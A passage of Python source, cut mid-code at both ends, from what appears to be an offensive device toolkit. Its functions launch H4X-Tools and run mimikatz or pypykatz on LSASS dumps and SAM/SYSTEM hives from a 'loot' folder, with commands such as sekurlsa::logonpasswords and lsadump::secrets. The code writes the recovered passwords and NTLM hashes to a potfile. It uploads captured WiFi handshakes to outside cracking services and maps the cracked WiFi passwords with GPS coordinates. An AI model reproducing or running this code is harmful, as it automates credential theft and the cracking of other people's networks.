    try:
        if sys.executable and Path(sys.executable).is_file():
            return sys.executable
    except OSError:
        pass
    return None


def _git_short_hash(repo_dir: Path) -> str:
    """Short git commit of *repo_dir* read from .git without spawning git."""
    try:
        git_dir = Path(repo_dir) / ".git"
        if not git_dir.exists():
            return ""
        if git_dir.is_file():
            text = git_dir.read_text(encoding="utf-8", errors="replace").strip()
            if text.startswith("gitdir:"):
                target = Path(text.split(":", 1)[1].strip())
                git_dir = target if target.is_absolute() else (Path(repo_dir) / target)
        head = (git_dir / "HEAD").read_text(encoding="utf-8", errors="replace").strip()
        if head.startswith("ref:"):
            ref = head.split(":", 1)[1].strip()
            ref_file = git_dir / ref
            if ref_file.is_file():
                sha = ref_file.read_text(encoding="utf-8", errors="replace").strip()
                if sha:
                    return sha[:7]
            packed = git_dir / "packed-refs"
            if packed.is_file():
                for line in packed.read_text(encoding="utf-8", errors="replace").splitlines():
                    if not line.strip() or line.startswith("#"):
                        continue
                    parts = line.split()
                    if len(parts) >= 2 and parts[1] == ref:
                        return parts[0][:7]
            return ""
        if re.fullmatch(r"[0-9a-fA-F]{7,40}", head):
            return head[:7]
    except OSError:
        return ""
    return ""


def _h4x_meta_str(text: str, field: str) -> str:
    match = re.search(r"^[ \t]+" + field + r"\s*=\s*[\"']([^\"'\n]+)[\"']", text, re.M)
    return match.group(1).strip() if match else ""


def _h4x_meta_aliases(text: str) -> list[str]:
    match = re.search(r"^[ \t]+aliases\s*=\s*\(([^)]*)\)", text, re.M)
    if not match:
        return []
    return re.findall(r"[\"']([^\"']+)[\"']", match.group(1))


def h4x_tools_catalog(clone_dir: Path | str) -> list[dict]:
    """Static scan of tools/*.py for BaseTool metadata (id, name, aliases, order).

    Needs no Python run: it reads the same class attributes H4X-Tools'
    discover_tools() uses, so the tile and health probe work before the
    requirements are installed.  Full descriptions come from `--list-tools`.
    """
    base = Path(clone_dir) / "tools"
    found: list[dict] = []
    try:
        files = sorted(base.glob("*.py"))
    except OSError:
        return found
    for path in files:
        stem = path.stem
        if stem.startswith("_") or stem == "base":
            continue
        try:
            text = path.read_text(encoding="utf-8", errors="replace")
        except OSError:
            continue
        tool_id = _h4x_meta_str(text, "id")
        name = _h4x_meta_str(text, "name")
        if not tool_id or not name:
            continue
        order_match = re.search(r"^[ \t]+order\s*=\s*(\d+)", text, re.M)
        found.append({
            "id": tool_id,
            "name": name,
            "aliases": _h4x_meta_aliases(text),
            "order": int(order_match.group(1)) if order_match else 999,
            "module": stem,
        })
    found.sort(key=lambda item: (item["order"], item["name"].lower()))
    return found


def _h4x_tools_clone_candidates(root: Path) -> list[Path]:
    """Clone dirs at *root*, one level below it (and under common sub-dirs)."""
    found: list[Path] = []
    if _is_h4x_tools_clone_dir(root):
        return [root]
    try:
        children = sorted(root.iterdir(), key=lambda item: item.name.lower())
    except OSError:
        return found
    for child in children:
        name = child.name
        if name.startswith(".") or name in H4X_TOOLS_SKIP_DIRS:
            continue
        try:
            if not child.is_dir():
                continue
        except OSError:
            continue
        if _is_h4x_tools_clone_dir(child):
            found.append(child)
            continue
        if "h4x" in name.lower() and (child / ".git").exists():
            found.append(child)
            continue
        if name.lower() in H4X_TOOLS_SUBDIRS:
            try:
                nested = sorted(child.iterdir(), key=lambda item: item.name.lower())
            except OSError:
                continue
            for grand in nested:
                if grand.name.startswith(".") or grand.name in H4X_TOOLS_SKIP_DIRS:
                    continue
                if _is_h4x_tools_clone_dir(grand):
                    found.append(grand)
    return found


def find_h4x_tools_clone(cfg: dict | None = None) -> dict | None:
    """Locate the vil/H4X-Tools git clone (default roots: /opt/loki, /opt, ~, repo).

    Returns {"path", "source", "entry", "entry_rel", "git"} or None.  When
    several clones exist the one with a launchable interpreter wins.
    """
    ranked: list[tuple[int, str, Path, str, Path | None]] = []
    seen: set[str] = set()
    for root, source in h4x_tools_clone_roots(cfg):
        for path in _h4x_tools_clone_candidates(root):
            try:
                key = os.path.normcase(str(path.resolve()))
            except OSError:
                key = os.path.normcase(str(path))
            if key in seen:
                continue
            seen.add(key)
            entry = h4x_tools_clone_entry(path)
            python = h4x_tools_python(path, cfg)
            ranked.append((0 if (entry and python) else 1, str(path).lower(), path, source, entry))
    if not ranked:
        return None
    ranked.sort(key=lambda item: (item[0], item[1]))
    _rank, _name, path, source, entry = ranked[0]
    return {
        "path": str(path),
        "source": source,
        "entry": str(entry) if entry is not None else "",
        "entry_rel": H4X_TOOLS_ENTRY if entry is not None else "",
        "git": (path / ".git").exists(),
    }


def h4x_tools_clone_info(cfg: dict | None = None) -> dict:
    """JSON-safe record of the H4X-Tools clone: found, path, python, version, tools."""
    clone = find_h4x_tools_clone(cfg)
    if not clone:
        return {"found": False}
    path = str(clone["path"])
    python = h4x_tools_python(path, cfg) or ""
    venv = bool(python) and any(_same_path(python, Path(path) / rel) for rel in H4X_TOOLS_VENV_PYTHONS)
    catalog = h4x_tools_catalog(path)
    entry = str(clone.get("entry") or "")
    return {
        "found": True,
        "path": path,
        "source": clone["source"],
        "entry": entry,
        "entry_rel": str(clone.get("entry_rel") or ""),
        "python": python,
        "venv": venv,
        "git": bool(clone.get("git")),
        "version": _git_short_hash(Path(path)) or "26",
        "tools": len(catalog),
        "tool_ids": [item["id"] for item in catalog][:32],
        "launchable": bool(entry and python),
        "via": "venv" if venv else ("python" if python else "none"),
    }


def h4x_tools_clone_binary(cfg: dict | None = None) -> str | None:
    """The clone's h4xtools.py when it can launch here (python found).

    Wired as EngineSpec.discover, so a clone in the checkout wins over PATH
    binaries (the h4x-tools launcher); otherwise the stand-in reports why.
    """
    info = h4x_tools_clone_info(cfg)
    if not info.get("found"):
        return None
    if not info.get("entry") or not info.get("python"):
        return None
    return str(info["entry"])


def h4x_tools_clone_line(clone: dict | None) -> str:
    """One-line tools-list description of a discovered H4X-Tools clone."""
    info = clone if isinstance(clone, dict) else {}
    path = str(info.get("path") or "")
    if not path:
        return ""
    version = str(info.get("version") or "26")
    tools_n = int(info.get("tools") or 0)
    if info.get("entry") and info.get("python"):
        return f"{path} · {H4X_TOOLS_ENTRY} · build {version} · {tools_n} tools"
    if info.get("entry"):
        return f"{path} · {H4X_TOOLS_ENTRY} · no python interpreter"
    return f"{path} · no {H4X_TOOLS_ENTRY}"


def h4x_tools_clone_fix(clone: dict | None) -> str:
    """One-step hint for a clone that cannot launch h4xtools.py yet."""
    info = clone if isinstance(clone, dict) else {}
    if info.get("launchable"):
        return "none — running"
    if not info.get("found"):
        return f"git clone {H4X_TOOLS_REPO}.git /opt/loki/h4x-tools && bash tools/install_capture_engines.sh"
    path = str(info.get("path") or "/opt/loki/h4x-tools")
    return (
        f"sudo apt-get install -y python3-venv python3-pip && cd {path} && "
        "python3 -m venv .venv && .venv/bin/pip install -r requirements.txt"
    )


def h4x_tools_deps_ok(python: str | None, clone_dir: Path | str | None = None) -> bool:
    """True when *python* can import colorama (h4xtools.py imports it on start)."""
    if not python:
        return False
    key = (str(python), str(clone_dir or ""))
    now = time.monotonic()
    cached = H4X_TOOLS_DEPS_CACHE.get(key)
    if cached and (now - cached[0]) < H4X_TOOLS_DEPS_TTL:
        return cached[1]
    ok = False
    if clone_dir:
        base = Path(clone_dir)
        try:
            if (base / ".venv" / "requirements.loki-ok").exists():
                ok = True
            elif any(base.glob(".venv/lib/python*/site-packages/colorama")):
                ok = True
            elif (base / ".venv" / "Lib" / "site-packages" / "colorama").is_dir():
                ok = True
        except OSError:
            ok = False
    if not ok:
        env = dict(os.environ)
        env["PYTHONDONTWRITEBYTECODE"] = "1"
        try:
            proc = subprocess.run(
                [str(python), "-c", "import colorama"],
                stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL, timeout=8, env=env,
            )
            ok = proc.returncode == 0
        except Exception:
            ok = False
    H4X_TOOLS_DEPS_CACHE[key] = (now, ok)
    return ok


def _h4x_tools_args(cfg: dict) -> list[str]:
    raw = (cfg or {}).get("args")
    if isinstance(raw, (list, tuple)):
        return [str(part) for part in raw if str(part)]
    if isinstance(raw, str) and raw.strip():
        import shlex

        return shlex.split(raw)
    return list(H4X_TOOLS_DEFAULT_ARGS)


def build_h4x_tools(cfg: dict, env: dict) -> list[str] | None:
    """One H4X-Tools run: `h4xtools.py --list-tools --no-internet-check` by default.

    [plugins.capture_engines.engines.h4x_tools] args = [...] replaces the flags
    (e.g. ["--wifi-finder", "--no-internet-check"] or ["--local-users"]).
    """
    binary = str(env.get("binary") or H4X_TOOLS_ENTRY)
    args = _h4x_tools_args(cfg)
    if binary.lower().endswith(".py"):
        clone_dir = Path(binary).resolve().parent
        python = h4x_tools_python(str(clone_dir), cfg) or sys.executable
        if not python:
            return None
        return [str(python), binary, *args]
    return [binary, *args]


_H4X_TOOLS_LINE = re.compile(r"^\*\s*(\d{1,3})\.\s+(.+?)\s+\(([^)]*)\)\s+-\s+(.*)$")
_H4X_ANSI = re.compile(r"\x1b\[[0-9;?]*[A-Za-z]")


def _h4x_strip_ansi(text: Any) -> str:
    return _H4X_ANSI.sub("", str(text or ""))


def parse_h4x_tools_listing(text: str) -> list[dict]:
    """Parse the `Available Tools:` block printed by `h4xtools.py --list-tools`."""
    tools: list[dict] = []
    in_tools = False
    for raw in str(text or "").splitlines():
        line = raw.rstrip("\r")
        stripped = line.strip()
        if not stripped:
            if in_tools and tools:
                break
            continue
        if stripped.lower().startswith("available tools"):
            in_tools = True
            continue
        if not in_tools:
            continue
        if set(stripped) <= {"-"}:
            continue
        if stripped.endswith(":") and not stripped.startswith("*"):
            break
        match = _H4X_TOOLS_LINE.match(stripped)
        if match:
            tools.append({
                "index": int(match.group(1)),
                "name": match.group(2).strip(),
                "aliases": [part.strip() for part in match.group(3).split(",") if part.strip()],
                "description": match.group(4).strip(),
            })
            continue
        if tools and (line.startswith(" ") or line.startswith("\t")):
            tools[-1]["description"] += " " + stripped
    return tools


def _h4x_first_error(text: str, limit: int = 100) -> str:
    lines = [line.strip() for line in str(text or "").splitlines() if line.strip()]
    for tokens in (("error", "no module", "not found", "exception"), ("traceback",)):
        for line in lines:
            low = line.lower()
            if any(tok in low for tok in tokens):
                return _shorten(line, limit)
    return _shorten(lines[-1], limit) if lines else ""


def _after_h4x_tools(cfg: dict, env: dict) -> dict:
    """Store the run output + parsed catalog under <run_dir>/h4x and report it."""
    paths = env["paths"]
    out_dir = h4x_tools_out_dir(cfg, paths)
    try:
        text = Path(str(env.get("log_path") or "")).read_text(encoding="utf-8", errors="replace")
    except OSError:
        text = ""
    # The supervisor appends to logs/h4x_tools.log; only the last run counts.
    idx = text.rfind("H4X-Tools build:")
    chunk = _h4x_strip_ansi(text[idx:] if idx >= 0 else text[-65536:])
    build_match = re.search(r"H4X-Tools build:\s*([^\s-]+)", chunk)
    build = build_match.group(1) if build_match else ""
    tools = parse_h4x_tools_listing(chunk)
    rc = env.get("rc")
    try:
        out_dir.mkdir(parents=True, exist_ok=True)
        (out_dir / H4X_TOOLS_LAST_FILE).write_text(chunk[-32768:], encoding="utf-8")
        (out_dir / H4X_TOOLS_CATALOG_FILE).write_text(
            json.dumps({
                "updated": time.time(),
                "rc": rc,
                "ok": rc in (0, None),
                "build": build,
                "count": len(tools),
                "tools": tools,
            }, indent=2),
            encoding="utf-8",
        )
    except OSError:
        logger.debug("Could not write H4X-Tools output to %s", out_dir, exc_info=True)
    if rc not in (0, None):
        err = _h4x_first_error(chunk)
        suffix = f": {err}" if err else ""
        return {"detail": f"H4X-Tools exited {rc}{suffix} — see logs/h4x_tools.log"}
    if tools:
        return {"detail": f"H4X-Tools {build or 'run'}: {len(tools)} tools -> h4x/{H4X_TOOLS_CATALOG_FILE}"}
    if build:
        return {"detail": f"H4X-Tools {build}: ran ok (no tool list in output)"}
    return {"detail": "H4X-Tools ran ok"}


def _standin_h4x_tools(cfg: dict, env: dict) -> dict:
    paths = env["paths"]
    info = h4x_tools_clone_info(cfg)
    tools_n = int(info.get("tools") or 0) if info.get("found") else 0
    if not info.get("found"):
        detail = (
            "Python stand-in (not h4xtools): no H4X-Tools clone found — "
            f"git clone {H4X_TOOLS_REPO} /opt/loki/h4x-tools"
        )
    elif not info.get("entry"):
        detail = f"Python stand-in (not h4xtools): clone {info['path']} has no {H4X_TOOLS_ENTRY}"
    elif not info.get("python"):
        detail = (
            f"Python stand-in (not h4xtools): clone {info['path']} has {tools_n} tools but no "
            "python interpreter — install python3"
        )
    else:
        detail = (
            f"Python stand-in (not h4xtools): clone {info['path']} ({tools_n} tools, "
            f"build {info.get('version') or '26'}) is not launching"
        )
    try:
        run_dir = Path(paths["run_dir"])
        run_dir.mkdir(parents=True, exist_ok=True)
        (run_dir / H4X_TOOLS_STANDIN_FILE).write_text(
            json.dumps({
                "updated": time.time(),
                "found": bool(info.get("found")),
                "path": str(info.get("path") or ""),
                "version": str(info.get("version") or ""),
                "tools": tools_n,
                "python": str(info.get("python") or ""),
                "detail": detail,
            }),
            encoding="utf-8",
        )
    except OSError:
        pass
    return {"detail": detail}


def mimikatz_loot_dir(cfg: dict, paths: dict) -> Path:
    """Directory where Windows credential loot is dropped (<run_dir>/loot)."""
    raw = str((cfg or {}).get("loot_dir") or "").strip()
    if raw:
        return Path(raw).expanduser()
    return Path(paths["run_dir"]) / "loot"


def _file_key(path: Path) -> str:
    try:
        stat = path.stat()
    except OSError:
        return ""
    return f"{path.name}|{int(stat.st_size)}|{int(stat.st_mtime)}"


def _mimikatz_seen_path(paths: dict) -> Path:
    return Path(paths["run_dir"]) / MIMIKATZ_SEEN_FILE


def _mimikatz_seen_keys(paths: dict) -> list[str]:
    try:
        data = json.loads(_mimikatz_seen_path(paths).read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return []
    if isinstance(data, dict):
        data = data.get("seen")
    if not isinstance(data, list):
        return []
    return [str(item) for item in data if item]


def _mimikatz_mark_seen(paths: dict, keys: list[str]) -> None:
    if not keys:
        return
    seen = _mimikatz_seen_keys(paths)
    for key in keys:
        if key and key not in seen:
            seen.append(key)
    seen = seen[-MIMIKATZ_SEEN_LIMIT:]
    path = _mimikatz_seen_path(paths)
    try:
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(
            json.dumps({"updated": time.time(), "seen": seen}), encoding="utf-8"
        )
    except OSError:
        logger.debug("Could not write mimikatz seen file %s", path, exc_info=True)


def mimikatz_loot_items(cfg: dict, paths: dict) -> list[dict]:
    """Pending Windows credential loot (oldest first), skipping parsed items.

    A `*.dmp` / `*.mdmp` file is one LSASS minidump item.  A `SAM` +
    `SYSTEM` hive pair (optionally with `SECURITY`) is one registry item:
    `lsadump::sam` reads the local accounts and `lsadump::secrets` the LSA
    secrets when SECURITY is present.  Items already recorded in
    mimikatz_seen.json (written after a successful run) are skipped, so the
    same dump is never parsed twice.
    """
    loot = mimikatz_loot_dir(cfg, paths)
    try:
        entries = sorted(loot.iterdir())
    except OSError:
        return []
    seen = set(_mimikatz_seen_keys(paths))
    items: list[dict] = []
    hives: dict[str, Path] = {}
    for path in entries:
        if not path.is_file():
            continue
        suffix = path.suffix.lower()
        stem = (path.stem if suffix else path.name).lower()
        if suffix in MIMIKATZ_LOOT_EXTS:
            key = _file_key(path)
            if key and key not in seen:
                items.append({"kind": "minidump", "file": path, "key": key})
        elif suffix in MIMIKATZ_HIVE_EXTS and stem in ("sam", "system", "security"):
            hives.setdefault(stem, path)
    if "sam" in hives and "system" in hives:
        keys = [_file_key(hives[name]) for name in ("sam", "system", "security") if name in hives]
        key = "hives|" + "|".join(keys)
        if all(keys) and key not in seen:
            items.append({
                "kind": "hives",
                "sam": hives["sam"],
                "system": hives["system"],
                "security": hives.get("security"),
                "key": key,
            })
    return items


def _mk_arg(path: Path) -> str:
    text = str(path)
    return f'"{text}"' if any(ch.isspace() for ch in text) else text


def _is_pypykatz(binary: str) -> bool:
    return Path(str(binary or "")).name.lower().startswith("pypykatz")


def build_mimikatz(cfg: dict, env: dict) -> list[str] | None:
    """Command for the next loot item: mimikatz console or pypykatz CLI.

    Returns None when nothing new is waiting in the loot dir.  mimikatz runs
    every pending item in one console invocation (each argv element is one
    command); pypykatz takes one input per run.
    """
    paths = env["paths"]
    items = mimikatz_loot_items(cfg, paths)
    if not items:
        return None
    binary = str(env.get("binary") or "mimikatz")
    potfile = str(paths.get("mimikatz_potfile") or "")
    if _is_pypykatz(binary):
        item = items[0]
        if item["kind"] == "minidump":
            argv = [binary, "lsa", "minidump", str(item["file"])]
        else:
            argv = [binary, "registry", str(item["system"]), "--sam", str(item["sam"])]
            if item.get("security") is not None:
                argv += ["--security", str(item["security"])]
        if potfile:
            argv += ["-o", potfile]
        return argv
    commands: list[str] = []
    for item in items:
        if item["kind"] == "minidump":
            commands.append(f"sekurlsa::minidump {_mk_arg(item['file'])}")
            commands.append("sekurlsa::logonpasswords")
            commands.append("sekurlsa::ekeys")
        else:
            commands.append(
                f"lsadump::sam /sam:{_mk_arg(item['sam'])} /system:{_mk_arg(item['system'])}"
            )
            if item.get("security") is not None:
                commands.append(
                    f"lsadump::secrets /system:{_mk_arg(item['system'])} "
                    f"/security:{_mk_arg(item['security'])}"
                )
    commands.append("exit")
    argv = [binary, *commands]
    wine = mimikatz_wine(cfg)
    if wine and binary.lower().endswith(".exe"):
        # Windows mimikatz.exe on Linux: hand it to wine with the same commands
        argv = [wine, binary, *commands]
    return argv


_MIMIKATZ_FIELD = re.compile(
    r"^\s*(?:\*\s*)?(username|user name|domain|password|ntlm|nt)\s*[:=]\s*(.*?)\s*$",
    re.IGNORECASE,
)


def parse_mimikatz_credentials(text: str) -> list[tuple[str, str]]:
    """Pull (account, secret) pairs out of mimikatz / pypykatz console output.

    Tracks the last Username/Domain seen and pairs each Password/NTLM value
    with it; empty, `(null)` and `*` placeholders are skipped.  Pairs come
    back in first-seen order with duplicates removed.
    """
    pairs: list[tuple[str, str]] = []
    seen: set = set()
    user = ""
    domain = ""
    for raw in str(text or "").splitlines():
        match = _MIMIKATZ_FIELD.match(raw)
        if not match:
            continue
        field = match.group(1).lower()
        value = match.group(2).strip()
        if field in ("username", "user name"):
            user = value
            domain = ""
            continue
        if field == "domain":
            domain = value
            continue
        secret = value
        if not secret or secret.lower() in ("(null)", "null", "*"):
            continue
        if not user or user.lower() in ("(null)", "null", "*"):
            continue
        clean_domain = "" if domain.lower() in ("(null)", "null") else domain
        account = f"{clean_domain}\\{user}" if clean_domain else user
        pair = (account, secret)
        if pair not in seen:
            seen.add(pair)
            pairs.append(pair)
    return pairs


def _write_mimikatz_potfile(path: Path, pairs: list[tuple[str, str]]) -> int:
    """Append new `account:secret` lines to mimikatz.potfile; return the total."""
    try:
        existing = [
            line.strip()
            for line in path.read_text(encoding="utf-8", errors="replace").splitlines()
            if line.strip()
        ]
    except OSError:
        existing = []
    have = set(existing)
    for account, secret in pairs:
        line = f"{account}:{secret}"
        if line not in have:
            have.add(line)
            existing.append(line)
    try:
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(
            "\n".join(existing) + ("\n" if existing else ""), encoding="utf-8"
        )
    except OSError:
        logger.debug("Could not write mimikatz potfile %s", path, exc_info=True)
    return len(existing)


def _after_mimikatz(cfg: dict, env: dict) -> dict:
    """Post-run step: parse the console log into mimikatz.potfile, mark loot seen."""
    paths = env["paths"]
    rc = env.get("rc")
    items = mimikatz_loot_items(cfg, paths)
    if not items:
        return {}
    binary = str(env.get("binary") or "")
    used = items[:1] if _is_pypykatz(binary) else items
    log_path = Path(
        str(env.get("log_path") or (Path(paths["run_dir"]) / "logs" / "mimikatz.log"))
    )
    try:
        text = log_path.read_text(encoding="utf-8", errors="replace")
    except OSError:
        text = ""
    pairs = parse_mimikatz_credentials(text)
    potfile = Path(paths["mimikatz_potfile"])
    total = _write_mimikatz_potfile(potfile, pairs)
    if rc not in (0, None):
        return {
            "detail": (
                f"mimikatz exited {rc}; loot kept for retry — "
                f"{potfile.name} has {total} credential(s)"
            )
        }
    _mimikatz_mark_seen(paths, [item["key"] for item in used])
    clone = find_mimikatz_clone(cfg)
    if _is_pypykatz(binary):
        label = "pypykatz"
    elif clone and clone.get("exe") and _same_path(binary, clone.get("exe")):
        label = "mimikatz clone"
    else:
        label = "mimikatz"
    return {
        "detail": (
            f"{label}: {len(pairs)} credential(s) -> {potfile.name} "
            f"({total} saved, {len(used)} loot item(s) parsed)"
        )
    }


def _standin_mimikatz(cfg: dict, env: dict) -> dict:
    paths = env["paths"]
    loot = mimikatz_loot_dir(cfg, paths)
    items = mimikatz_loot_items(cfg, paths)
    potfile = Path(paths["mimikatz_potfile"])
    saved = 0
    if potfile.exists():
        try:
            saved = sum(
                1 for line in potfile.read_text(encoding="utf-8", errors="replace").splitlines()
                if line.strip()
            )
        except OSError:
            saved = 0
    try:
        Path(paths["run_dir"]).mkdir(parents=True, exist_ok=True)
        (Path(paths["run_dir"]) / MIMIKATZ_STANDIN_FILE).write_text(
            json.dumps({"updated": time.time(), "pending": len(items), "saved": saved}),
            encoding="utf-8",
        )
    except OSError:
        pass
    clone = mimikatz_clone_info(cfg)
    # The clone note leads so it survives the 140-char tools-row reason clip:
    # the engine row must say why the clone is not the one running.
    prefix = "Python stand-in (not mimikatz)"
    if clone.get("found"):
        if clone.get("exe_rel"):
            if clone.get("wine"):
                prefix += f": clone {clone['path']} has {clone['exe_rel']} (wine {clone['wine']})"
            else:
                prefix += f": clone {clone['path']} has {clone['exe_rel']} but wine is missing"
        else:
            prefix += f": clone {clone['path']} is source only (add x64/mimikatz.exe from a release)"
    if items:
        detail = (
            f"{prefix}; {len(items)} loot item(s) waiting in {loot} "
            f"(install mimikatz or pypykatz) — {saved} credential(s) already in {potfile.name}"
        )
    else:
        detail = (
            f"{prefix}; no new loot — drop an LSASS .dmp or SAM+SYSTEM hives in {loot}; "
            f"{saved} credential(s) in {potfile.name}"
        )
    return {"detail": detail}


# HTTP upload helper (requests when present, stdlib multipart otherwise)

def _post_file(url: str, fields: dict, file_field: str, path: Path, timeout: float = 30.0) -> tuple[int, str]:
    try:
        data = Path(path).read_bytes()
    except OSError as exc:
        return 0, str(exc)
    try:
        import requests  # type: ignore
    except Exception:
        requests = None
    if requests is not None:
        try:
            with open(path, "rb") as fh:
                response = requests.post(
                    url, data=fields,
                    files={file_field: (Path(path).name, fh)},
                    timeout=timeout,
                )
            return int(response.status_code), ""
        except Exception as exc:
            return 0, str(exc)
    status, body = standins.http_post_multipart(
        url, fields, file_field, Path(path).name, data, timeout=timeout
    )
    return status, ("" if status else body.decode("utf-8", "replace")[:200])


# Built-in helper engines (no external binary required)

def _helper_wpa_sec(cfg: dict, env: dict) -> dict:
    key = str(cfg.get("api_key") or os.environ.get("LOKI_WPA_SEC_API_KEY", "") or "")
    files = _capture_files(env["paths"])
    uploaded: set = env["uploaded"]
    pending = [p for p in files if str(p) not in uploaded]
    queue_path = Path(env["paths"]["run_dir"]) / "queue" / "wpa_sec.json"
    try:
        standins.write_queue(queue_path, [p.name for p in pending])
    except Exception:
        logger.debug("Could not write wpa_sec queue", exc_info=True)
    if not key:
        return {
            "status": "ok",
            "detail": (
                f"local queue: {len(pending)} capture(s) pending — "
                "optional upgrade: set api_key or LOKI_WPA_SEC_API_KEY to upload"
            ),
        }
    if not pending:
        return {"status": "ok", "detail": "local queue empty — all captures uploaded"}
    url = str(cfg.get("url") or "https://wpa-sec.stanev.org/")
    sent = 0
    error = ""
    for path in pending:
        status, err = _post_file(url, {"key": key}, "file", path)
        if 200 <= status < 300:
            uploaded.add(str(path))
            sent += 1
        else:
            error = err or f"HTTP {status}"
            break
    if error:
        return {
            "status": "degraded",
            "detail": f"upload failed ({error}); {len(pending) - sent} capture(s) queued locally",
        }
    return {"status": "ok", "detail": f"uploaded {sent} capture file(s) to wpa-sec"}


def _helper_onlinehashcrack(cfg: dict, env: dict) -> dict:
    email = str(cfg.get("email") or os.environ.get("LOKI_OHC_EMAIL", "") or "")
    files = [p for p in _capture_files(env["paths"]) if p.suffix in (".22000", ".pcapng", ".pcap", ".cap")]
    uploaded: set = env["uploaded"]
    pending = [p for p in files if str(p) not in uploaded]
    queue_path = Path(env["paths"]["run_dir"]) / "queue" / "onlinehashcrack.json"
    try:
        standins.write_queue(queue_path, [p.name for p in pending])
    except Exception:
        logger.debug("Could not write onlinehashcrack queue", exc_info=True)
    if not email:
        return {
            "status": "ok",
            "detail": (
                f"local queue: {len(pending)} capture(s) pending — "
                "optional upgrade: set email for onlinehashcrack"
            ),
        }
    if not pending:
        return {"status": "ok", "detail": "local queue empty — no new files to upload"}
    url = str(cfg.get("url") or "https://onlinehashcrack.com/")
    sent = 0
    error = ""
    for path in pending:
        status, err = _post_file(url, {"email": email}, "hash", path)
        if 200 <= status < 300:
            uploaded.add(str(path))
            sent += 1
        else:
            error = err or f"HTTP {status}"
            break
    if error:
        return {
            "status": "degraded",
            "detail": f"upload failed ({error}); {len(pending) - sent} file(s) queued locally",
        }
    return {"status": "ok", "detail": f"uploaded {sent} file(s) to onlinehashcrack"}


def _read_gps(paths: dict) -> dict | None:
    track = Path(paths["gps_track"])
    if not track.exists():
        return None
    fix: dict | None = None
    try:
        for line in track.read_text(encoding="utf-8", errors="replace").splitlines():
            try:
                record = json.loads(line)
            except ValueError:
                continue
            if record.get("class") == "TPV" and "lat" in record and "lon" in record:
                fix = {"lat": record.get("lat"), "lon": record.get("lon")}
    except OSError:
        return None
    return fix


def _helper_webgpsmap(cfg: dict, env: dict) -> dict:
    paths = env["paths"]
    map_dir = Path(paths["map_dir"])
    map_dir.mkdir(parents=True, exist_ok=True)
    fix = _read_gps(paths)
    captures = [p.name for p in _capture_files(paths)]
    cracks = parse_potfiles(paths, limit=50)
    payload = {
        "updated": time.time(),
        "location": fix,
        "captures": captures,
        "cracks": cracks,
    }
    (map_dir / "captures.json").write_text(json.dumps(payload, indent=2), encoding="utf-8")
    rows = "".join(
        f"<li>{c.get('ssid', '?')} — {c.get('passwd', '?')}</li>" for c in cracks
    )
    if fix:
        src = (
            "https://www.openstreetmap.org/export/embed.html?bbox="
            f"{fix['lon'] - 0.01:.5f}%2C{fix['lat'] - 0.01:.5f}%2C"
            f"{fix['lon'] + 0.01:.5f}%2C{fix['lat'] + 0.01:.5f}"
            "&layer=mapnik"
        )
        map_html = f'<iframe src="{src}" style="width:100%;height:320px;border:0"></iframe>'
    else:
        map_html = "<p>No GPS fix yet.</p>"
    page = (
        "<!doctype html><meta charset='utf-8'><title>Loki webgpsmap</title>"
        "<h1>Loki captures</h1>"
        f"{map_html}"
        f"<p>{len(captures)} capture file(s)</p><ul>{rows}</ul>"
    )
    index = map_dir / "index.html"
    index.write_text(page, encoding="utf-8")
    return {"status": "ok", "detail": f"{index} ({len(captures)} files, {len(cracks)} cracks)"}


def _helper_wigle(cfg: dict, env: dict) -> dict:
    paths = env["paths"]
    run_dir = Path(paths["run_dir"])
    run_dir.mkdir(parents=True, exist_ok=True)
    fix = _read_gps(paths) or {}
    lat = fix.get("lat", "")
    lon = fix.get("lon", "")
    cracks = parse_potfiles(paths, limit=200)
    lines = [
        "MAC,SSID,AuthMode,FirstSeen,Channel,RSSI,CurrentLatitude,CurrentLongitude,AltitudeMeters,AccuracyMeters,Type"
    ]
    for crack in cracks:
        ssid = str(crack.get("ssid", "")).replace(",", " ")
        lines.append(
            f"{crack.get('mac', '')},{ssid},[WPA2-PSK],{int(time.time())},,{crack.get('rssi', '')},"
            f"{lat},{lon},0,0,WIFI"
        )
    csv_path = run_dir / "wigle.csv"
    csv_path.write_text("\n".join(lines) + "\n", encoding="utf-8")
    api_name = str(cfg.get("api_name") or os.environ.get("WIGLE_API_NAME", "") or "")
    api_token = str(cfg.get("api_token") or os.environ.get("WIGLE_API_TOKEN", "") or "")
    if not (api_name and api_token):
        return {"status": "ok", "detail": f"exported {len(cracks)} rows to {csv_path} (local CSV; optional: set api_name/api_token to upload)"}
    try:
        import requests  # type: ignore
    except Exception:
        return {"status": "degraded", "detail": f"exported {len(cracks)} rows to {csv_path}; upload skipped: requests not installed"}
    try:
        with open(csv_path, "rb") as fh:
            response = requests.post(
                "https://api.wigle.net/api/v2/file/upload",
                auth=(api_name, api_token),
                files={"file": (csv_path.name, fh)},
                timeout=60,
            )
        return {
            "status": "ok" if 200 <= response.status_code < 300 else "degraded",
            "detail": f"exported {len(cracks)} rows; wigle upload HTTP {response.status_code}",
        }
    except Exception as exc:
        return {"status": "degraded", "detail": f"exported {len(cracks)} rows; wigle upload failed: {exc}"}


# Potfile parsing (shared by UI + webgpsmap/wigle helpers)

def parse_potfile_line(line: str, source: str = "") -> dict | None:
    """Parse one hashcat-22000 or wpa-sec style potfile line."""
    line = (line or "").strip()
    if not line:
        return None
    if line.startswith("WPA*"):
        parts = line.split("*")
        ssid = ""
        passwd = ""
        if len(parts) > 5:
            try:
                ssid = bytes.fromhex(parts[5]).decode("utf-8", "replace")
            except ValueError:
                ssid = parts[5]
        if len(parts) > 6:
            passwd = parts[6]
            # hashcat stores the recovered PSK hex-encoded in some versions.
            try:
                decoded = bytes.fromhex(passwd).decode("utf-8")
                if decoded and all(32 <= ord(ch) < 127 for ch in decoded):
                    passwd = decoded
            except (ValueError, UnicodeDecodeError):
                pass
        return {
            "ssid": ssid,
            "passwd": passwd,
            "key": f"{ssid}|{passwd}",
            "mac": parts[3] if len(parts) > 3 else "",
            "client": parts[4] if len(parts) > 4 else "",
            "pmkid": parts[2] if len(parts) > 2 else "",
            "source": source,
            "raw": line,
        }
    sep = ":" if ":" in line else ("*" if "*" in line else None)
    if sep is None:
        return None
    parts = [part.strip() for part in line.split(sep)]
    if len(parts) >= 4:
        return {
            "ssid": parts[-2],
            "passwd": parts[-1],
            "key": f"{parts[-2]}|{parts[-1]}",
            "mac": parts[-4],
            "client": parts[-3],
            "source": source,
